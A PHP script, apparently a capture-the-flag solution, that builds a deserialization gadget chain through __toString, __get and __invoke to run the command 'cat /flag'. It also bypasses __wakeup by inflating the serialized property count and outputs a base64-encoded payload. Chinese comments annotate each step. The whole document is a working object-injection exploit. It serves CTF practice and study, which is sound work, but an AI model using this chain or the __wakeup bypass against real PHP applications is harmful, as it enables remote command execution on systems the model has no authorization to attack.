<?php
class F { public $user; public $passwd; public $notes; }
class T { public $sth; }
class C { public $whoami; }
class NSS { public $cmd; }

$t = new T();
$c = new C();
$nss = new NSS();
$f = new F();

$nss->cmd = "cat /flag"; // 你要执行的命令
$c->whoami = $nss;       // C 触发 __invoke
$t->sth = $c;            // T 触发 __get
$f->user = "SWPU";       // 绕过 destruct 判断
$f->passwd = "NSS";      // 绕过 destruct 判断
$f->notes = $t;          // F 触发 __toString

$ser = serialize($f);
// 绕过 __wakeup：将 NSS 类的属性个数从 1 改为 2 (或更大)
$ser = str_replace('O:3:"NSS":1:', 'O:3:"NSS":2:', $ser);

// 最终提交的 payload (Base64编码)
echo base64_encode($ser);
?>
